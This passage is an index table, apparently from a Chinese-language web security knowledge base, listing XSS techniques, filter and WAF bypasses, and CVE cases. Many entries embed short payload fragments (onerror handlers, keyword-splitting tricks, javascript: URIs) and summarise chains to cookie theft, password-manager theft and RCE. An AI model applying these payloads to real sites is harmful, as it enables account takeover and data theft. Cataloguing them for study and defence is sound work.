| [PHP header() 遇换行符报错不发送该响应头：filename 塞 %0a 让 Content-Disposition: attachment 失效，被服务端抓取回显的 HTML 在目标源直接渲染 XSS](web-generic-xss-php-header-newline-error-content-disposition-bypass.md) | verified | medium | 2026-12-22 |
| [PHP multipart 字段 name 注入伪造 $_FILES 文件名：文本域 name 里追加 name=fileToUpload; filename="<img onerror>.jpg"，不真正上传文件也能让上传回显页打出跨域反射 XSS](web-generic-xss-multipart-field-name-injection-files-name-xss.md) | verified | medium | 2026-12-22 |
| [PHP MVC 控制器加载失败错误页拼接路由参数：c/m 传入 HTML 标签在前后台错误回显中反射执行](web-generic-xss-cms-controller-file-error-route-param-reflect.md) | verified | high | 2026-12-14 |
| [PHP 全局过滤只重写 $_POST/$_GET/$_COOKIE：代码从 $_REQUEST 取参仍是原始值，属性闭合绕过消毒触发 XSS](web-generic-xss-request-superglobal-sanitizer-gap.md) | verified | high | 2026-12-14 |
| [PHP_SELF 回显 + 相对路径 CSS 的 RPO：PATH_INFO 段 {}*{background-color:red}*{} 被当 CSS 生效；再注 {}*{behavior:url(xss.png)}*{} 让 IE 的 HTC scriptlet <scriptlet><implements type=behavior/><script> 执行 JS](web-generic-xss-rpo-php-self-relative-css-behavior-htc-scriptlet.md) | verified | medium | 2026-12-22 |
| [PHPCMS 9.6.3 会员积分兑换存储型 XSS：fromvalue=0.6 经 intval 变 0 绕过点数校验，to 参数 explode('_') 后随 sys_auth 加密发 phpsso changecredit 进 messagequeue，后台「通信信息」未过滤输出触发 onmousemove=alert(1)](web-generic-xss-phpcms963-change-credit-to-messagequeue-stored.md) | verified | medium | 2026-12-21 |
| [phpMyAdmin < 4.8.3 $GLOBALS 污染 XSS：mysql.user 行字段被写入全局变量，text_dir 未过滤输出到导航下拉框执行脚本](web-generic-xss-phpmyadmin-globals-pollution-mysql-user-text-dir.md) | verified | high | 2026-12-09 |
| [phpMyAdmin Designer 数据库/表名存储型 XSS：Twig |raw 原样输出恶意表名，低权限用户打管理员（CVE-2019-18622 实为 XSS）](web-generic-xss-phpmyadmin-designer-table-name-twig-raw.md) | verified | high | 2026-12-14 |
| [phpStudy Windows 面板登录名 XSS + 内置计划任务 CSRF：管理端 1-click 命令执行](web-generic-xss-phpstudy-panel-login-name-csrf-scheduled-task-rce.md) | verified | medium | 2026-11-09 |
| [phpwcms image_zoom.php 的 show 参数 base64 解码后拼进 img 标签属性区：strip_tags 防不住属性注入，?onerror= 触发反射型 XSS](web-generic-xss-phpwcms-image-zoom-show-base64-attr-xss.md) | verified | high | 2026-12-15 |
| [PNG 像素隐写承载 JS + canvas getImageData 还原 eval：借 CSP 白名单图片域（ACAO *）绕过 script-src](web-generic-xss-csp-bypass-png-canvas-hidden-js.md) | verified | high | 2026-12-14 |
| [postMessage 接收端 Origin 正则未按域名标签边界匹配：注册形似域名（如 aaaevoa.me 命中 /^http:\/\/.*evoa\.me$/）绕过 e.origin 校验，经 innerHTML 触发 DOM XSS 窃取 Cookie](web-generic-xss-postmessage-origin-regex-lookalike-domain-bypass.md) | verified | medium | 2026-12-17 |
| [postMessage 消息体经 Object.assign(window, e.data) 合并：攻击者给 window 定义任意全局变量，补全后续 eval 所需的标识符](web-generic-xss-postmessage-object-assign-window-global-injection.md) | verified | high | 2026-12-16 |
| [PowerDNS Recursor 内建 Web 管理界面 XSS：把 <script> 作为 DNS 查询名（QNAME）发往递归服务器，Web 页展示查询记录时未转义即执行脚本](web-generic-xss-powerdns-recursor-query-name-webui.md) | verified | high | 2026-12-20 |
| [Roundcube CVE-2024-42009：邮件正文 SVG animate 事件 XSS 窃取信箱与密码重置令牌](web-generic-xss-roundcube-cve-2024-42009-email-token-theft.md) | verified | high | 2026-11-05 |
| [RPO 相对路径覆盖：URL 重写把服务端 HTML 当 JS 加载，绕过客户端过滤执行注入代码](web-generic-xss-rpo-relative-path-overwrite.md) | verified | high | 2026-11-08 |
| [RPO 编码斜杠穿越变体：主文档 URL 用 ..%2f.. 让服务端解码后回溯到含相对 script 的模板页，浏览器不解码 %2f 使相对脚本请求仍路由到攻击者可控纯文本内容并当 JS 执行](web-generic-xss-rpo-encoded-slash-traversal-relative-script.md) | verified | high | 2026-12-21 |
| [RPO 编码问号 + 编码斜杠穿越：nginx 解码 %3f/%2f 并归一化 .. 返回含相对 ../x.js 的页面，浏览器不解码使 ../x.js 命中带 val=alert(1) 的查询回显页，输出被当 JS 执行](web-generic-xss-rpo-encoded-question-mark-traversal-relative-script.md) | verified | high | 2026-12-22 |
| [Safari 允许域名含特殊字符：Host 头/主机名被反射进 HTML（form action 属性、jQuery .html、Apache 404 错误页）即得反射 XSS，%0C 拆关键字绕过滤](web-generic-xss-safari-special-char-hostname-reflection-xss.md) | verified | medium | 2026-12-17 |
| [Safari 证书错误页 hostname 注入 XSS（CVE-2018-4133）：通配符证书不覆盖多级子域即触发错误页，配合同网 MITM 与密码管理器自动填充窃取站点口令](web-generic-xss-safari-certificate-error-page-hostname-injection-cve-2018-4133.md) | verified | medium | 2026-12-17 |
| [sanitize-html 原型污染 mXSS：污染 Object.prototype.innerText，任意白名单标签后原样拼接未转义内容执行 XSS](web-generic-xss-sanitize-html-prototype-pollution-innertext-mxss.md) | verified | high | 2026-11-20 |
| [sanitize-html 通配符属性白名单原型污染：Object.prototype['*'] 注入 onload 让 iframe 事件属性通过过滤](web-generic-xss-sanitize-html-wildcard-attribute-map-prototype-pollution.md) | verified | medium | 2026-11-21 |
| [Script Gadget 绕过 XSS 防御：五类 gadget（字符串操作/元素创建/函数创建/JS 执行/表达式解析）与 DOM 污点分析半自动发现](web-generic-xss-script-gadget-classes-taint-discovery.md) | verified | medium | 2026-12-17 |
| [script src 白名单先 decodeURIComponent 再正则、赋值却用原串：http://trusted.example%2f@localhost/x.js 借 userinfo @ 让浏览器实际加载 localhost](web-generic-xss-url-whitelist-decode-userinfo-at-script-src-bypass.md) | verified | high | 2026-12-17 |
| [script 标签被过滤时的 XSS 替代执行载体：SVG、事件处理器与 javascript 伪协议](web-generic-xss-scriptless-execution-vectors.md) | verified | high | 2026-11-04 |
| [SCRIPT_NAME 变量注入反射 XSS：URL 路径中的引号经 ThinkPHP __APP__ 原样输出，逃出 href 属性触发 onmouseover](web-generic-xss-script-name-path-attribute-injection.md) | verified | high | 2026-11-16 |
| [SeaCMS 会员资料存储型 XSS 打超管：scbase64ript 绕过过滤窃取会话，再用后台 admin_manager/admin_ip 写马 getshell](web-generic-xss-seacms-member-email-superadmin-cookie-admin-write-rce.md) | verified | high | 2026-12-14 |
| [Self-XSS 借邮件退订链接升级为未授权存储型 XSS：报告名称在邮件退订页无鉴权原样回显](web-generic-xss-self-xss-unsubscribe-link-unauth-stored-escalation.md) | verified | high | 2026-12-18 |
| [self-XSS 经 CSRF 自动创建资源放大：仅自己可见的存储型 XSS 变成可打任意登录用户](web-generic-xss-self-xss-csrf-auto-create.md) | verified | medium | 2026-11-11 |
| [Self-XSS 经 OAuth 登录 CSRF 放大为可打任意用户：无 state 的回调 /oauth/callback?code= 把受害者登进攻击者账号，借 iframe + SSO 切回受害者会话并同源读取其资料](web-generic-xss-self-xss-oauth-login-csrf-iframe-sso-escalation.md) | verified | high | 2026-12-16 |
| [Service Worker 持久化 XSS：注册同源恶意 SW 拦截 fetch 改写响应，经 JSONP 回调或 document.domain 跨子域投递](web-generic-xss-service-worker-persistent-response-rewrite.md) | verified | medium | 2026-11-18 |
| [shishuocms 目录名称未实体编码：新增目录名存 script，管理员权限页目录列表渲染触发后台存储型 XSS](web-generic-xss-shishuocms-directory-name-admin-permission-stored.md) | verified | high | 2026-12-11 |
| [Slack Post 富文本 HTML 注入（area/map 绕过标签黑名单）→ 应用内跳转覆盖 Electron preload → nodeIntegration RCE](web-generic-xss-slack-post-area-map-electron-preload-rce.md) | verified | high | 2026-11-21 |
| [SlickQuiz 分数保存接口未授权存储型 XSS：name/email/score 未转义回显，管理员查看即执行并可借会话拖凭据](web-generic-xss-wordpress-slickquiz-save-score-unauth-stored.md) | verified | high | 2026-12-14 |
| [SOME 受限回调利用：类 JSONP 的 callback 只允许 \w+（不能写点号方法链）时改调站内既有无参函数，经 window.opener.document.innerHTML 把攻击者资料写进同源父页触发 XSS](web-generic-xss-some-limited-callback-existing-function-opener-innerhtml-xss.md) | verified | medium | 2026-12-22 |
| [SOME 同源方法执行：可控 JSONP callback 写点号方法链 + window.open/opener 同源编排，调用敏感页任意方法（自动关注/授权/点击）](web-generic-xss-some-jsonp-callback-window-opener-method-execution.md) | verified | high | 2026-12-14 |
| [SOME 攻击：encodeURI 未编码 & 覆盖 JSONP callback，经 top.x.document.write 往同源 iframe 分片写入脚本执行任意 JS](web-generic-xss-some-jsonp-callback-document-write-staging.md) | verified | high | 2026-11-21 |
| [Spring Boot RBAC 后台用户/部门名称存储型 XSS：低权用户写入，管理员列表查看时触发](web-generic-xss-spring-rbac-user-dept-name-stored.md) | verified | high | 2026-11-07 |
| [SQL 在线执行页用 select 0x<hex> 输出未转义脚本构成 XSS：CSRF 自动表单打管理员，后台仅 127.0.0.1 可访问时把 form action 指向 http://127.0.0.1/ 命中本机会话](web-generic-xss-sql-console-hex-literal-result-csrf-localhost-admin.md) | verified | medium | 2026-12-21 |
| [SQL 报错页原样回显查询语句导致的反射型 XSS：BlueCMS ad_js.php 与熊海CMS 后台登录](web-generic-xss-sql-error-message-query-reflection.md) | verified | medium | 2026-11-15 |
| [SSL 证书检测站点 XSS：给自签 X.509 证书的 CN/O/OU 等字段填入 <script>，在线证书检查工具（Symantec SSL Toolbox）原样渲染字段值即在检测站源执行 JS](web-generic-xss-x509-certificate-field-ssl-checker.md) | verified | high | 2026-12-20 |
| [SSM 网校课程搜索反射型 XSS：@ModelAttribute 查询对象 courseName 经 JSP EL 未编码回显到 input value 属性](web-generic-xss-ssm-edu-course-search-el-value-reflected.md) | verified | medium | 2026-12-20 |
| [Steam 聊天客户端 OEMBED 嵌入白名单被 codepen.io 穿透：白名单 provider 可托管任意 JS，聊天消息里的嵌入即可在客户端内执行脚本（CEF XSS）](web-generic-xss-oembed-whitelist-codepen-arbitrary-js-embed.md) | verified | medium | 2026-12-18 |
| [String.replace 替换串里的 `$'` / 反向引用模式展开：用户输入作 replacement 时拼接模板上下文绕过 JSON.stringify 引号](web-generic-xss-string-replace-replacement-pattern-dollar-expansion.md) | verified | high | 2026-12-15 |
| [SVG animate values 多值走私绕过 WAF：keyTimes=0;0;1 跳过安全值或 fill=freeze 停在 javascript: 载荷，配合 HTML 实体与控制字符混淆](web-generic-xss-svg-animate-values-smuggling-keytimes-fill.md) | verified | high | 2026-12-13 |
| [SVG 动画元素绕过标签/事件/href 黑名单：animateTransform onbegin 自动触发与 animate 动态写入 javascript href](web-generic-xss-svg-animation-blacklist-bypass.md) | verified | high | 2026-11-14 |
| [Swagger UI configUrl/url 参数加载外部配置导致 DOM XSS](web-generic-xss-swagger-ui-configurl-dom-xss.md) | verified | medium | 2026-11-05 |
| [text/plain 内容类型绕过：服务端按响应首字节嗅探 Content-Type（Apache Magic MIME），以 <b 开头判为 text/html、<?xml 开头判为 text/xml](web-generic-xss-content-sniff-first-byte-magic-mime.md) | verified | medium | 2026-12-20 |
| [ThinkPHP 论坛留言 get_client_ip 盲信 X-Forwarded-For 入库 + 20 字符限长下分三条留言拼接脚本闭合片段，后台评论管理页未转义 href/script 上下文触发存储型 XSS](web-generic-xss-thinkphp-forum-get-client-ip-xff-content-split-admin-stored.md) | verified | medium | 2026-12-15 |
| [ThinkPHP5 CMS 后台发布内容仅 content 字段 htmlspecialchars：title/tags/description/keywords 直存库，前端文章页/单页/友链原样输出致存储型 XSS](web-generic-xss-thinkphp-cms-admin-item-fields-partial-htmlspecialchars-stored.md) | verified | high | 2026-12-14 |
| [ThinkPHP5 前台留言接口 input('put.') 整包入库不设列白名单：PUT 任意列写 guestbook，后台触发存储型 XSS](web-generic-xss-thinkphp-api-put-whole-array-insert-stored-guestbook.md) | verified | high | 2026-11-15 |
| [ThinkPHP5 后台功能 input('post.') + Model allowField(true)->save() 未配置验证集：任意字段原样入库，后台列表回显触发存储型 XSS](web-generic-xss-thinkphp-model-save-empty-validate-stored.md) | verified | high | 2026-12-14 |
| [ThinkPHP5.0 模板变量原样输出（5.1 才 htmlentities）+ 前台留言整包入库：Hsycms sendemail 留言 → 后台 book 列表未过滤存储型 XSS](web-generic-xss-thinkphp50-template-raw-var-hsycms-book-stored.md) | verified | high | 2026-12-15 |
| [TinyMCE CVE-2020-12648：净化器忽略元素顺序与上下文状态切换，iframe+textarea 包裹使 onerror img 逃逸为可执行节点](web-generic-xss-tinymce-cve-2020-12648-context-state-order-mxss.md) | verified | high | 2026-11-17 |
| [Tmall_demo 三处存储型 XSS：商品名称/标题、订单详细地址/卖家留言、管理员昵称未编码回显](web-generic-xss-tmall-product-order-admin-nickname-stored.md) | verified | medium | 2026-11-07 |
| [Typora CVE-2023-2317：恶意 Markdown 的 embed 加载 typora:// 内部 updater 页，labels 参数经 innerHTML 造成 DOM XSS，再用 top.eval 进主窗口调 reqnode('child_process') 执行命令](web-generic-xss-typora-cve-2023-2317-typora-protocol-updater-dom-xss-reqnode-rce.md) | verified | high | 2026-11-13 |
| [URL 自动抓取 title 回填富文本未转义存储型 XSS：在社区帖文发布自建页面链接，服务端爬取远程 <title> 文本当 HTML 渲染，title 里的 HTML/JS 在浏览帖子的用户浏览器执行](web-generic-xss-url-title-fetch-richtext-stored.md) | verified | medium | 2026-12-22 |
| [UTF-7 编码嗅探 XSS 绕过：页面未声明 charset 时浏览器按 UTF-7 解码，用 +ADw-script+AD4- 编码载荷绕开 < > 字面过滤](web-generic-xss-utf7-encoding-sniffing-filter-bypass.md) | verified | low | 2026-12-17 |
| [Vue 3 teleport 传送注入：<teleport to=script:nth-child(2)> 把文本节点移入既有空白 script 标签执行，to=style 可注入 CSS](web-generic-xss-vue-teleport-text-to-script-style.md) | verified | medium | 2026-11-20 |
| [Vue 3 反向传送：模板表达式以](web-generic-xss-vue-reverse-teleport-expression-queryselector.md) | verified | medium | 2026-11-20 |
| [Vue mXSS 结合 CSP 绕过：突变载荷改用 Vue @error 表达式，由框架事件系统执行，绕过只拦截原生事件处理器的 CSP](web-generic-xss-vue-mxss-csp-event-handler-bypass.md) | verified | medium | 2026-11-20 |
| [Vue 动态组件 is 属性渲染 script 标签：<x is=script src=//...>（v2）与 <component is=script ...>（v3）从外部加载脚本执行](web-generic-xss-vue-dynamic-component-is-script-src.md) | verified | high | 2026-11-20 |
| [Vue 模板/指令表达式注入：作用域函数 .constructor 取宿主 Function 执行任意 JS（v2 _c/_v/_s，v3 _openBlock/_Vue.h/$emit）](web-generic-xss-vue-template-expression-scope-function-constructor.md) | verified | high | 2026-11-20 |
| [Vue 解析模板引发 mXSS：属性名混入引号 / 多层 svg-noscript 在 Vue 重解析后突变，把被 HTML 过滤器放行的反射输入变成可执行 DOM](web-generic-xss-vue-attribute-quote-svg-noscript-mxss.md) | verified | medium | 2026-11-20 |
| [WAF 保护下的存储型 XSS：冷门 HTML5 事件 FUZZ、逗号表达式隐藏 alert 特征与长度截断适配](web-generic-xss-waf-cold-event-comma-operator-truncation.md) | verified | high | 2026-11-05 |
| [wangmarket 后台存储型 XSS：角色描述与模板内容未接 filterXss，多角色体系下后台 XSS 可窃取总管理/代理 Cookie](web-generic-xss-wangmarket-role-description-template-stored.md) | verified | high | 2026-12-12 |
| [WCMS 注册用户名存储型 XSS：filter 黑名单只滤 *./?-%! 标点，img onerror 载荷不含黑名单字符直达后台用户列表](web-generic-xss-wcms-register-username-blacklist-punctuation-bypass.md) | verified | high | 2026-12-10 |
| [with 作用域链中的变量升级：块内缺失属性赋值落到全局改写 location 触发 javascript: XSS，及 __proto__/window/constructor 泄露](web-generic-xss-with-scope-escalation-global-location.md) | verified | medium | 2026-12-14 |
| [WKCMS 后台列表 data-title/data-msg 属性未编码：文档标题闭合双引号注入 script，管理员打开列表触发存储型 XSS](web-generic-xss-wkcms-admin-data-title-attribute-stored.md) | verified | high | 2026-11-16 |
| [wkhtmltopdf HTML 注入读本地文件并破解 /etc/shadow 登录后台](web-generic-xss-wkhtmltopdf-local-file-read-shadow-login.md) | verified | high | 2026-11-06 |
| [WordPress 5.0 Gutenberg Shortcode 块存储型 XSS（CVE-2019-16219）：HTML 实体在错误预览中被解码，投稿者注入 onerror，管理员触发后建管理员账号并改插件 getshell](web-generic-xss-wordpress-gutenberg-shortcode-entity-decode-stored-xss.md) | verified | high | 2026-12-14 |
| [WordPress All In One WP Security & Firewall 4.1.4–4.1.9 后台反射型 XSS：get_current_tab() 用 sanitize_text_field($_GET[tab]) 做 handler 路由，render_tab3() 把未过滤的 $_REQUEST[tab] 拼进 hidden input 的 value；GET tab=tab3 选中 render_tab3、POST 同名 tab（request_order=GP 下覆盖 $_REQUEST）注入 "><script> 属性逃逸](web-generic-xss-wordpress-aiowps-dashboard-render-tab3-request-reflected-xss.md) | verified | medium | 2026-12-20 |
| [WordPress CVE-2024-4439：头像块 esc_attr__ 先转义格式串后 sprintf 代入作者名，存储型 XSS 逃逸 aria-label](web-generic-xss-wordpress-cve-2024-4439-avatar-esc-attr-format-order.md) | verified | high | 2026-11-09 |
| [WordPress IMPress for IDX Broker 订阅者可控 recaptcha Site Key 经 update_option 原样入库并在后台回显：存储型 XSS（CVE-2020-11512）](web-generic-xss-wordpress-idx-broker-recaptcha-update-option-stored-xss.md) | verified | high | 2026-11-22 |
| [WordPress Media Library Assistant <2.82 设置页搜索参数 s 未转义直接拼入结果标题：后台反射型 XSS（2.82 起 esc_attr 过滤）](web-generic-xss-wordpress-mla-settings-search-reflected.md) | verified | high | 2026-12-13 |
| [WordPress 上传失败响应以 text/html 反射 multipart filename：无上传权限时构造恶意文件名触发反射型 XSS](web-generic-xss-wordpress-upload-error-filename-reflected-text-html.md) | verified | medium | 2026-12-14 |
| [WordPress 主题 WYSIWYG 页面元素把文章元数据原样拼进前端输出：作者把 post meta 设为 payload 的存储型 XSS（Jupiter）](web-generic-xss-wordpress-jupiter-wysiwyg-post-meta-stored.md) | verified | low | 2026-12-20 |
| [WordPress 后台 XSS 借 update.php?action=install-plugin + _wpnonce 让 WP 自动从插件库安装插件（恶意外挂插件在库中即自动落站，再启用）](web-generic-xss-wordpress-update-php-install-plugin-nonce.md) | verified | low | 2026-12-22 |
| [WordPress 后台 XSS 经 plugin-editor 写带合法插件头的 hello.php 后门：缺插件头不被识别，写好后从 plugins.php 抓激活链接启用，访问首页即向攻击者 XHR 外带 Cookie](web-generic-xss-wordpress-plugin-editor-backdoor-plugin-activate.md) | verified | medium | 2026-12-22 |
| [WordPress 后台 XSS 经 plugin-editor.php 读 nonce 把 hello.php 改成 phpinfo：再从 phpinfo 的 HTTP_COOKIE 行解析出 HttpOnly 会话 Cookie 外带](web-generic-xss-wordpress-plugin-editor-write-phpinfo-read-httponly-cookie.md) | verified | medium | 2026-12-22 |
| [WordPress 后台 XSS 经某 SEO 插件 file-editor 改 .htaccess：整站 mod_rewrite Redirect 到黑页，或写 deny from all 让全站返回 403](web-generic-xss-wordpress-seo-plugin-file-editor-htaccess-rewrite.md) | verified | medium | 2026-12-22 |
| [WordPress 后台 XSS 经某备份插件 admin-ajax 的 subaction=httpget&curl=1 发起任意 GET（SSRF/内网探测），subaction=phpinfo 可直接看 phpinfo](web-generic-xss-wordpress-backup-plugin-admin-ajax-curl-ssrf.md) | verified | medium | 2026-12-22 |
| [WordPress 插件后台 overview 页面回显 $_GET['skin'] 到 HTML 属性：构造带 payload 的链接在管理员上下文执行 JS 的反射型 XSS（Google Map Pro）](web-generic-xss-wordpress-plugin-overview-skin-get-reflected.md) | verified | low | 2026-12-20 |
| [WordPress 插件未授权 AJAX（wp_ajax_nopriv）响应 HTML 注入：POST 参数回显进 HTML 单引号属性 + json_encode 未加 JSON_HEX_TAG 且响应 Content-Type 为 text/html → 未认证反射型 XSS](web-generic-xss-wordpress-nopriv-ajax-json-encode-html-injection.md) | verified | medium | 2026-12-20 |
| [WordPress 文章预览把 %uXXXX 解码为 HTML 实体：投稿者存储 javascript%u003A 链接，管理员预览点击触发存储型 XSS](web-generic-xss-wordpress-preview-percent-u-decode-javascript-scheme.md) | verified | high | 2026-12-14 |
| [WordPress 统计插件（≤12.0.9）后台 Referrers 页（top-referring.php）rangeend/rangestart 未过滤反射型 XSS（CVE-2017-10991）](web-generic-xss-wordpress-referrers-rangeend-rangestart-reflected-cve-2017-10991.md) | verified | high | 2026-12-22 |
| [WordPress 评论属性 shortcode_parse_atts 解码 C 风格转义：\x3a 还原成冒号，管理员重存评论后 javascript: 链接生效](web-generic-xss-wordpress-comment-shortcode-escape-sequence-javascript-href.md) | verified | medium | 2026-12-14 |
| [WP Statistics 存储型 XSS：插件按 X-Forwarded-For 取访客 IP 且不校验，header 中的 payload 入库后在管理后台访客模块渲染执行](web-generic-xss-wp-statistics-forwarded-ip-stored-admin.md) | verified | high | 2026-12-14 |
| [X-Frame-Options/CSP 只保护 200 响应：畸形路径 /%2e%2e%2f 造 400、超长 URL 造 414、巨型 Cookie 令服务器报错，iframe 无保护头的错误页后注入脚本](web-generic-xss-xfo-csp-missing-error-response-force-iframe-400-414-cookie.md) | verified | high | 2026-12-21 |
| [X-XSS-Protection 1;mode=block + 服务端把 script 替换为空：用大小写 <Script> 与 docuscriptment/loscriptcation 混淆，删后恰好还原 document/location 且响应与 URL 失配绕过 XSS Auditor](web-generic-xss-auditor-script-strip-identifier-rebuild-bypass.md) | verified | medium | 2026-12-18 |
| [Xmind 2020 主题 HTML XSS 经大纲视图触发 Electron nodeIntegration 命令执行](web-generic-xss-xmind2020-topic-audio-onerror-electron-rce.md) | verified | high | 2026-11-17 |
| [XML 反射点 XSS：xmlns:a 绑定 XHTML 命名空间，用 a:body onload 绕过 script 标签过滤触发 JS](web-generic-xss-xml-xhtml-namespace-body-onload.md) | verified | low | 2026-11-14 |
| [XML 响应 CDATA 闭合后注入 XHTML 命名空间 script：text/xml 下的 XSS 绕过标签过滤](web-generic-xss-xml-cdata-breakout-xhtml-namespace-script.md) | verified | medium | 2026-12-14 |
| [XSS WAF 关键字过滤补充向量：元素属性名当变量、任意内置对象 .constructor 取 Function、方括号内逗号表达式拼函数名](web-generic-xss-runtime-function-name-construction-vectors.md) | verified | high | 2026-12-14 |
| [XSS WAF 绕过：按标签/属性/事件/JS 四段拆分 fuzz 找放行集合，用不常见 HTML5 标签事件与 setTimeout 十六进制转义构造 payload](web-generic-xss-waf-component-fuzz-uncommon-tags-js-escape.md) | verified | high | 2026-12-14 |
| [XSS WAF 过滤 iframe/window 关键字：ES6 字符串拼接 "ifr"+"ame" 绕过，动态创建 iframe 载入 admin.php 经 contentWindow 读源码并用 XMLHttpRequest 外带](web-generic-xss-iframe-keyword-concat-waf-bypass-admin-source-read.md) | verified | medium | 2026-12-16 |
| [XSS 事件属性正则过滤强制双引号匹配：改用无引号 onmouseover=alert(1) 绕过](web-generic-xss-on-handler-regex-unquoted-attr-bypass.md) | verified | high | 2026-12-21 |
| [XSS 关键字过滤绕过：JS 字符串拼接（eval 分段 / top["al"+"ert"]）与注释、标签优先级混淆（<<script>、title 抢先闭合、反斜杠吞引号）](web-generic-xss-keyword-concat-comment-tag-priority.md) | verified | high | 2026-12-17 |
| [XSS 字符替换/黑名单绕过：双写、大小写、空白替代与实体编码](web-generic-xss-filter-bypass-encoding-obfuscation.md) | verified | high | 2026-11-04 |
| [XSS 引号过滤绕过：HTML 属性值省略引号 / JS 上下文用反引号（模板字面量）替代单双引号](web-generic-xss-quote-filter-backtick-unquoted-attr.md) | verified | high | 2026-12-17 |
| [XSS 敏感数据外带多通道：JSONP 回调 / new Image() 图片信标 / 双通道备份与随机切换 / 伪装合法 CDN 域名 / 按 CSP 选通道](web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel.md) | verified | medium | 2026-11-08 |
| [XSS 注入伪造登录表单窃取密码管理器（ChromeIPass/KeePass）自动填充口令：JS 点击 username 唤起 cip-ui-menu-item 候选项并点击自动填 password，读 value 后 location.hostname 十六进制外带](web-generic-xss-password-manager-autofill-cip-ui-menu-item-click-steal.md) | verified | high | 2026-12-16 |
| [XSS 用 canvas.toDataURL 转载入仅本机可访问的同源图片：new Image→drawImage→toDataURL 取 base64 再 POST 外带，urlencoded 传输时 + 变空格需还原](web-generic-xss-canvas-todataurl-localhost-image-base64-exfil.md) | verified | medium | 2026-12-21 |
| [XSS 用 unescape() 解码 URL 编码的外链地址绕过 // 拦截：createElement('script').src=unescape('http%3A%2F%2F...')](web-generic-xss-unescape-urlencoded-external-script-src-bypass.md) | verified | high | 2026-12-16 |
| [XSS 窃取 HttpOnly 会话：登录接口用已有会话 Cookie 空 body 重放即在响应体回显 session（Set-Cookie 仍为 httpOnly），同源 XHR 读响应体拿会话值外带](web-generic-xss-httponly-session-login-response-body-xhr-steal.md) | verified | medium | 2026-12-21 |
| [XSS 绕过 URL 地址过滤：URL 编码、十进制/八进制/十六进制 IP、协议相对 //、反斜杠 \\\\ 与中文句号域名](web-generic-xss-url-filter-bypass-ip-encoding.md) | verified | high | 2026-12-17 |
| [XSS 编码绕过：HTML 十进制实体、JS \\u / \\x / 八进制字符串、String.fromCharCode、unescape(URL 编码)、atob(base64) 与 data:text/html URI](web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64.md) | verified | high | 2026-12-17 |
| [XSS 蠕虫 / 同源 iframe 表单提交：JSONP 回调调 frames[0].retweet_btn_form.submit 自动转发、alert 同步阻塞等加载，同法 parent.frames[0].oauth_form.submit 做 OAuth 授权 CSRF](web-generic-xss-worm-same-origin-iframe-form-submit-retweet-oauth-csrf.md) | verified | high | 2026-12-16 |
| [XSS 载荷藏进 location.hash 尾部：eval(location.hash.slice(1)) / substr+setTimeout / Function / constructor / execScript / javascript: 伪协议与注释拼接多执行器](web-generic-xss-location-hash-tail-eval-executor-payload.md) | verified | high | 2026-12-16 |
| [XSS 过滤只拦带空格的 onerror/onload：用引号闭合紧贴事件属性（<img src=""onerror=...>）省略空格绕过](web-generic-xss-onerror-no-space-quote-separator-bypass.md) | verified | high | 2026-12-18 |
| [XSS 过滤器抛异常时把被拦截内容拼进错误消息导致反射型 XSS：MCMS XssHttpServletRequestWrapper 的「参数异常:」回显](web-generic-xss-xsswrapper-businessexception-content-reflect.md) | verified | high | 2026-11-10 |
| [XSS 过滤器按 includes 白名单决定是否过滤：配置只含 */search.do 时其余页面全部绕过，任意功能点存储型 XSS](web-generic-xss-filter-include-url-scope-bypass.md) | verified | medium | 2026-12-13 |
| [XSS 过滤器禁函数名字面量时的调用替换：Object.keys(self)[i] 按索引调用 alert（for..in+正则找索引）、self['$']['globalEval']/getScript、eval+atob 动态插脚本](web-generic-xss-js-no-function-name-object-keys-self-index-jquery-globaleval-getscript.md) | verified | high | 2026-12-15 |
| [XSS 过滤器绕过：用 self/window/top/parent 全局对象方括号属性访问替代 document.cookie 点号写法，穿插注释与拼接/十六进制转义绕过关键字黑名单](web-generic-xss-js-global-object-bracket-property-comment-concat-bypass.md) | verified | high | 2026-12-15 |
| [XSS 过滤圆括号 () 的无括号弹窗：location.search 字符索引 / location.hash 注释拼接 / this.name+autofocus / %2 拼接百分号编码还原 alert](web-generic-xss-parenthesis-filter-location-search-hash-this-name-alert-bypass.md) | verified | high | 2026-12-16 |
| [XSS 过滤圆括号绕过：window.onerror=eval + throw 抛异常执行，\x28/\x29 十六进制转义避免字面括号（svg onload）](web-generic-xss-parenthesis-filter-throw-onerror-eval.md) | verified | high | 2026-12-17 |
| [XSS 过滤点号 . 的绕过：with(location)with(hash) 以属性名代替 location.hash，eval(alert(1)) 执行；with + 节点名对象动态插 script](web-generic-xss-with-statement-dot-filter-bypass.md) | verified | medium | 2026-12-16 |
| [XSS 过滤绕过：<link/rel=import href=外部HTML> 经 HTML Imports 加载并执行其中 <script>——无引号属性、反斜杠代斜杠、rel 配 href，绕过 script/img/on* 黑名单](web-generic-xss-link-rel-import-external-html-filter-bypass.md) | verified | high | 2026-12-20 |
| [XSS 黑名单与标签清洗顺序颠倒：al<c>ert / javasc<c>ript 拆分关键字，去标签后重组执行](web-generic-xss-keyword-tag-split-blacklist-order.md) | verified | medium | 2026-11-14 |
| [XSS 黑名单禁引号/String/加号：正则字面量 /.../ 当字符串源，btoa/atob+slice+concat 拼任意串，svg/onload=eval 执行](web-generic-xss-regex-literal-string-bypass-btoa-concat.md) | verified | high | 2026-12-18 |
| [XSSRequestWrapper 黑名单删除 vbscript: 的反向利用：<scrivbscript:pt>alert(1)</scrivbscript:pt> 经 stripXSS 删除后还原为 <script>alert(1)</script>](web-generic-xss-request-wrapper-vbscript-strip-rebuild-script.md) | verified | medium | 2026-12-19 |
| [YCCMS 3.4 /compile/1.php 直接 echo $_GET[art]：未过滤反射型 XSS](web-generic-xss-yccms-compile-art-reflected.md) | verified | high | 2026-11-17 |
| [YXcms 自定义表单输入 html_in 实体化、后台编辑页 html_out 再解码：留言内容存储型 XSS 进管理员后台](web-generic-xss-yxcms-html-in-html-out-decode-stored-xss.md) | verified | medium | 2026-11-16 |
| [Z-BlogPHP 插件管理列表 plugin.js 用单引号拼接插件 ID：新建 app_id=`aaaa'><svg onload=alert(1)>`，管理员打开插件管理页触发存储型 XSS（CVE-2018-9169，Self-XSS）](web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss.md) | verified | medium | 2026-12-21 |
